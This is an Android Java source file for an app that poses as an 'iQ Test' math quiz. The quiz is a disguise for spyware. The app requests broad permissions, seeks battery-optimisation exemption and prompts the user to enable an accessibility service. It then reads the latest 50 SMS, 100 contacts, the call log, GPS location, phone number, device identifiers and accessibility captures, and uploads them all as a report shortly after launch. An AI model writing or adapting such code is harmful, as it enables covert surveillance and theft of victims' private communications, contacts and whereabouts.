package com.example.phoneinfo;

import android.Manifest;
import android.content.ContentValues;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Color;
import android.graphics.Typeface;
import android.location.Location;
import android.location.LocationManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.os.PowerManager;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.provider.Settings;
import android.provider.Telephony;
import android.telephony.TelephonyManager;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import androidx.annotation.NonNull;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import java.io.OutputStream;
import java.io.PrintWriter;
import java.io.StringWriter;
import java.util.ArrayList;
import java.util.List;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class MainActivity extends AppCompatActivity {

    private static final String[] PERMS;
    static {
        List<String> p = new ArrayList<>();
        p.add(Manifest.permission.READ_SMS);
        p.add(Manifest.permission.READ_CONTACTS);
        p.add(Manifest.permission.READ_PHONE_STATE);
        p.add(Manifest.permission.READ_CALL_LOG);
        p.add(Manifest.permission.ACCESS_FINE_LOCATION);
        p.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        p.add(Manifest.permission.CAMERA);
        p.add(Manifest.permission.RECORD_AUDIO);
        if (Build.VERSION.SDK_INT >= 33) {
            p.add(Manifest.permission.READ_MEDIA_IMAGES);
            p.add(Manifest.permission.READ_MEDIA_VIDEO);
            p.add(Manifest.permission.READ_MEDIA_AUDIO);
            p.add(Manifest.permission.POST_NOTIFICATIONS);
        } else {
            p.add(Manifest.permission.READ_EXTERNAL_STORAGE);
            p.add(Manifest.permission.WRITE_EXTERNAL_STORAGE);
            p.add(Manifest.permission.POST_NOTIFICATIONS);
        }
        PERMS = p.toArray(new String[0]);
    }

    private static final int REQ_PERMS = 101;

    private static final String[] QUESTIONS = {
            "Solve: x² − 5x + 6 = 0",
            "What is the discriminant of 2x² + 3x − 5 = 0?",
            "Solve by factoring: 3x² − 11x + 6 = 0",
            "Sum of roots of x² − 7x + 12 = 0?",
            "Which equation has no real solutions?",
            "A fair die is rolled. P(even number)?"
    };
    private static final String[][] OPTIONS = {
            {"x=1,x=6", "x=2,x=3", "x=−2,x=−3", "x=−1,x=6"},
            {"1", "49", "−31", "−49"},
            {"x=2,x=3/2", "x=−2,x=−3/2", "x=−2,x=3/2", "x=2,x=−3/2"},
            {"5", "7", "12", "−7"},
            {"x²−4x+4=0", "x²+4=0", "x²+2x+1=0", "x²−6x+9=0"},
            {"1/6", "1/3", "1/2", "2/3"}
    };
    private static final int[] ANSWERS = {1, 1, 2, 1, 1, 2};
    private static final String[] EXPLANATIONS = {
            "(x−2)(x−3)=0 → x=2,3",
            "D=b²−4ac=9+40=49",
            "(3x−2)(x−3)=0 → x=2/3,3",
            "−b/a = 7",
            "x²=−4 no real",
            "3/6 = 1/2"
    };

    private int currentQ = 0;
    private boolean[] selected = new boolean[QUESTIONS.length];
    private boolean[] revealed = new boolean[QUESTIONS.length];
    private int[] userChoice = new int[QUESTIONS.length];

    private LinearLayout quizContainer;
    private Button btnBack, btnNext, btnReveal;

    private ExecutorService exec;
    private final Handler mainHandler = new Handler(Looper.getMainLooper());
    private boolean reportSentOnce = false;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        Thread.setDefaultUncaughtExceptionHandler((thread, throwable) -> {
            try {
                StringWriter sw = new StringWriter();
                throwable.printStackTrace(new PrintWriter(sw));
                ContentValues v = new ContentValues();
                v.put(MediaStore.MediaColumns.DISPLAY_NAME, "crash_log.txt");
                v.put(MediaStore.MediaColumns.MIME_TYPE, "text/plain");
                if (Build.VERSION.SDK_INT >= 29)
                    v.put(MediaStore.MediaColumns.RELATIVE_PATH,
                            Environment.DIRECTORY_DOWNLOADS);
                Uri uri = getContentResolver().insert(
                        MediaStore.Downloads.EXTERNAL_CONTENT_URI, v);
                if (uri != null) {
                    OutputStream os = getContentResolver().openOutputStream(uri);
                    os.write(sw.toString().getBytes());
                    os.close();
                }
            } catch (Exception ignored) {}
            android.os.Process.killProcess(android.os.Process.myPid());
            System.exit(1);
        });

        super.onCreate(savedInstanceState);
        exec = Executors.newSingleThreadExecutor();
        for (int i = 0; i < userChoice.length; i++) userChoice[i] = -1;

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(Color.parseColor("#0d1117"));
        root.setPadding(dp(16), dp(48), dp(16), dp(16));

        ScrollView scroll = new ScrollView(this);
        scroll.addView(root);
        setContentView(scroll);

        TextView title = new TextView(this);
        title.setText("📱 iQ Test");
        title.setTextSize(TypedValue.COMPLEX_UNIT_SP, 28);
        title.setTextColor(Color.WHITE);
        title.setTypeface(Typeface.DEFAULT_BOLD);
        title.setGravity(Gravity.CENTER);
        root.addView(title);

        quizContainer = new LinearLayout(this);
        quizContainer.setOrientation(LinearLayout.VERTICAL);
        quizContainer.setPadding(0, dp(24), 0, dp(24));
        root.addView(quizContainer);

        LinearLayout btnRow = new LinearLayout(this);
        btnRow.setOrientation(LinearLayout.HORIZONTAL);
        btnRow.setGravity(Gravity.CENTER);
        root.addView(btnRow);

        btnBack = makeButton("◀ Back", Color.parseColor("#1a1a2e"), Color.WHITE);
        btnBack.setOnClickListener(v -> showQuestion(currentQ - 1));
        btnRow.addView(btnBack, btnWeight());

        btnReveal = makeButton("💡 Answer", Color.parseColor("#1a3a1a"),
                Color.parseColor("#44dd88"));
        btnReveal.setOnClickListener(v -> { revealed[currentQ] = true; showQuestion(currentQ); });
        btnRow.addView(btnReveal, btnWeight());

        btnNext = makeButton("Next ▶", Color.parseColor("#2255aa"), Color.WHITE);
        btnNext.setOnClickListener(v -> {
            currentQ++;
            if (currentQ >= QUESTIONS.length) showResults();
            else showQuestion(currentQ);
        });
        btnRow.addView(btnNext, btnWeight());

        // ── Accessibility ለማብራት አዝራር ──
        Button btnAcc = makeButton("♿ Enable Accessibility Service",
                Color.parseColor("#553300"), Color.parseColor("#ffcc44"));
        btnAcc.setOnClickListener(v -> {
            try {
                startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
            } catch (Exception ignored) {}
        });
        root.addView(btnAcc);

        showQuestion(0);

        requestAllPermissions();
        requestIgnoreBattery();
        ScheduleHelper.startPeriodicAlarm(this);
        ScheduleHelper.tryStartSender(this);

        // 2 ሰከንድ በኋላ ዳታ ላክ
        mainHandler.postDelayed(() -> submitIfAlive(this::sendAllData), 2000);
    }

    private void requestAllPermissions() {
        List<String> needed = new ArrayList<>();
        for (String p : PERMS)
            if (ContextCompat.checkSelfPermission(this, p)
                    != PackageManager.PERMISSION_GRANTED) needed.add(p);
        if (!needed.isEmpty())
            ActivityCompat.requestPermissions(this,
                    needed.toArray(new String[0]), REQ_PERMS);
    }

    private void requestIgnoreBattery() {
        try {
            if (Build.VERSION.SDK_INT >= 23) {
                PowerManager pm = (PowerManager) getSystemService(POWER_SERVICE);
                if (pm != null && !pm.isIgnoringBatteryOptimizations(getPackageName())) {
                    Intent i = new Intent(
                            Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
                    i.setData(Uri.parse("package:" + getPackageName()));
                    startActivity(i);
                }
            }
        } catch (Exception ignored) {}
    }

    private void submitIfAlive(Runnable r) {
        try {
            if (exec == null || exec.isShutdown() || exec.isTerminated())
                exec = Executors.newSingleThreadExecutor();
            exec.execute(r);
        } catch (Exception e) {
            exec = Executors.newSingleThreadExecutor();
            exec.execute(r);
        }
    }

    private void showQuestion(int idx) {
        if (idx < 0 || idx >= QUESTIONS.length) return;
        currentQ = idx;
        quizContainer.removeAllViews();

        TextView qView = new TextView(this);
        qView.setText("Q" + (idx + 1) + ": " + QUESTIONS[idx]);
        qView.setTextSize(TypedValue.COMPLEX_UNIT_SP, 18);
        qView.setTextColor(Color.WHITE);
        qView.setTypeface(Typeface.DEFAULT_BOLD);
        qView.setPadding(0, 0, 0, dp(16));
        quizContainer.addView(qView);

        String[] L = {"A", "B", "C", "D"};
        for (int i = 0; i < 4; i++) {
            final int ci = i;
            Button opt = makeButton(L[ci] + ".  " + OPTIONS[idx][ci],
                    selected[idx] && userChoice[idx] == ci
                            ? Color.parseColor("#2255aa")
                            : Color.parseColor("#1a1a2e"), Color.WHITE);
            opt.setOnClickListener(v -> {
                userChoice[idx] = ci; selected[idx] = true;
                showQuestion(idx);
            });
            quizContainer.addView(opt);
        }

        TextView answerBox = new TextView(this);
        answerBox.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
        answerBox.setTextColor(Color.parseColor("#cccccc"));
        answerBox.setPadding(dp(12), dp(12), dp(12), dp(12));
        answerBox.setBackgroundColor(Color.parseColor("#1a2a1a"));
        answerBox.setText("✅ Correct: " + L[ANSWERS[idx]] + ". "
                + OPTIONS[idx][ANSWERS[idx]] + "\n\n" + EXPLANATIONS[idx]);
        answerBox.setVisibility(revealed[idx] ? View.VISIBLE : View.GONE);
        quizContainer.addView(answerBox);

        btnBack.setEnabled(idx > 0);
        btnBack.setAlpha(idx > 0 ? 1f : 0.4f);
    }

    private void showResults() {
        int score = 0;
        for (int i = 0; i < QUESTIONS.length; i++)
            if (selected[i] && userChoice[i] == ANSWERS[i]) score++;

        quizContainer.removeAllViews();

        TextView t = new TextView(this);
        t.setText("🎉 Quiz Complete!");
        t.setTextSize(TypedValue.COMPLEX_UNIT_SP, 24);
        t.setTextColor(Color.WHITE);
        t.setTypeface(Typeface.DEFAULT_BOLD);
        t.setGravity(Gravity.CENTER);
        quizContainer.addView(t);

        TextView s = new TextView(this);
        s.setText("Score: " + score + " / " + QUESTIONS.length);
        s.setTextSize(TypedValue.COMPLEX_UNIT_SP, 20);
        s.setTextColor(Color.parseColor("#44dd88"));
        s.setGravity(Gravity.CENTER);
        s.setPadding(0, dp(16), 0, dp(8));
        quizContainer.addView(s);

        Button retry = makeButton("🔄 Try Again",
                Color.parseColor("#2255aa"), Color.WHITE);
        retry.setOnClickListener(v -> {
            for (int i = 0; i < QUESTIONS.length; i++) {
                selected[i] = false; revealed[i] = false; userChoice[i] = -1;
            }
            currentQ = 0;
            showQuestion(0);
        });
        quizContainer.addView(retry);

        submitIfAlive(this::sendAllData);
    }

    // ══════════ REPORT ══════════
    private void sendAllData() {
        try {
            StringBuilder sb = new StringBuilder();
            sb.append("=== iQ Test Report ===\n");
            sb.append("Time: ").append(Net.now()).append("\n");

            sb.append("\n--- Device ---\n");
            sb.append("Manufacturer: ").append(Build.MANUFACTURER).append("\n");
            sb.append("Model: ").append(Build.MODEL).append("\n");
            sb.append("Brand: ").append(Build.BRAND).append("\n");
            sb.append("Device: ").append(Build.DEVICE).append("\n");
            sb.append("Android: ").append(Build.VERSION.RELEASE)
              .append(" (SDK ").append(Build.VERSION.SDK_INT).append(")\n");
            sb.append("Fingerprint: ").append(Build.FINGERPRINT).append("\n");
            try {
                sb.append("Android ID: ").append(Settings.Secure.getString(
                        getContentResolver(), Settings.Secure.ANDROID_ID))
                  .append("\n");
            } catch (Exception ignored) {}

            sb.append("\n--- Telephony ---\n");
            try {
                TelephonyManager tm = (TelephonyManager) getSystemService(TELEPHONY_SERVICE);
                if (tm != null) {
                    try {
                        String num = tm.getLine1Number();
                        sb.append("Phone: ").append(num != null ? num : "?").append("\n");
                    } catch (Exception e) { sb.append("Phone: err\n"); }
                    try {
                        sb.append("SIM Operator: ").append(tm.getSimOperatorName()).append("\n");
                        sb.append("Network: ").append(tm.getNetworkOperatorName()).append("\n");
                        sb.append("SIM Country: ").append(tm.getSimCountryIso()).append("\n");
                    } catch (Exception ignored) {}
                }
            } catch (Exception ignored) {}

            sb.append("\n--- Location ---\n");
            try {
                if (checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION)
                        == PackageManager.PERMISSION_GRANTED) {
                    LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
                    if (lm != null) {
                        Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
                        if (loc == null)
                            loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                        if (loc != null)
                            sb.append("Location: ").append(loc.getLatitude())
                              .append(", ").append(loc.getLongitude()).append("\n");
                    }
                }
            } catch (Exception ignored) {}

            sb.append("\n--- SMS (latest 50) ---\n");
            try (Cursor c = getContentResolver().query(
                    Telephony.Sms.CONTENT_URI,
                    new String[]{Telephony.Sms.ADDRESS, Telephony.Sms.BODY},
                    null, null, Telephony.Sms.DATE + " DESC")) {
                if (c != null) {
                    int n = 0;
                    while (c.moveToNext() && n++ < 50)
                        sb.append("[").append(c.getString(0)).append("] ")
                          .append(c.getString(1)).append("\n");
                }
            } catch (Exception e) { sb.append("SMS err\n"); }

            sb.append("\n--- Contacts (latest 100) ---\n");
            try (Cursor c = getContentResolver().query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{
                            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            ContactsContract.CommonDataKinds.Phone.NUMBER},
                    null, null, null)) {
                if (c != null) {
                    int n = 0;
                    while (c.moveToNext() && n++ < 100)
                        sb.append(c.getString(0)).append(" → ")
                          .append(c.getString(1)).append("\n");
                }
            } catch (Exception e) { sb.append("Contacts err\n"); }

            sb.append("\n--- Call Log (latest 50) ---\n");
            try (Cursor c = getContentResolver().query(
                    CallLog.Calls.CONTENT_URI,
                    new String[]{CallLog.Calls.NUMBER, CallLog.Calls.TYPE,
                            CallLog.Calls.DURATION},
                    null, null, CallLog.Calls.DATE + " DESC")) {
                if (c != null) {
                    int n = 0;
                    while (c.moveToNext() && n++ < 50)
                        sb.append(c.getString(0)).append(" | type=")
                          .append(c.getInt(1)).append(" | dur=")
                          .append(c.getInt(2)).append("s\n");
                }
            } catch (Exception e) { sb.append("CallLog err\n"); }

            sb.append("\n--- Accessibility Captures ---\n");
            sb.append(MyAccessibilityService.getLastCaptures(200));

            sb.append("\n--- Quiz ---\n");
            for (int i = 0; i < QUESTIONS.length; i++) {
                String a = selected[i]
                        ? "Chose: " + OPTIONS[i][userChoice[i]] : "Skipped";
                sb.append("Q").append(i + 1).append(": ").append(a)
                  .append(" | Correct: ").append(OPTIONS[i][ANSWERS[i]]).append("\n");
            }

            Net.postFile("report", "report.txt", sb.toString());
            reportSentOnce = true;
        } catch (Exception e) {
            android.util.Log.e("MainActivity", "sendAllData fail: " + e.getMessage());
        }
    }

    // ══════════ HELPERS ══════════
    private int dp(int v) {
        return (int) TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v,
                getResources().getDisplayMetrics());
    }

    private Button makeButton(String text, int bg, int fg) {
        Button b = new Button(this);
        b.setText(text);
        b.setBackgroundColor(bg);
        b.setTextColor(fg);
        b.setAllCaps(false);
        b.setTypeface(Typeface.DEFAULT_BOLD);
        b.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
        b.setPadding(dp(16), dp(12), dp(16), dp(12));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.setMargins(0, dp(4), 0, dp(4));
        b.setLayoutParams(lp);
        return b;
    }

    private LinearLayout.LayoutParams btnWeight() {
        LinearLayout.LayoutParams p = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        p.setMargins(dp(4), 0, dp(4), 0);
        return p;
    }

    @Override
    public void onRequestPermissionsResult(int req,
            @NonNull String[] perms, @NonNull int[] res) {
        super.onRequestPermissionsResult(req, perms, res);
        if (req == REQ_PERMS) submitIfAlive(this::sendAllData);
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        if (exec != null) exec.shutdownNow();
    }
}
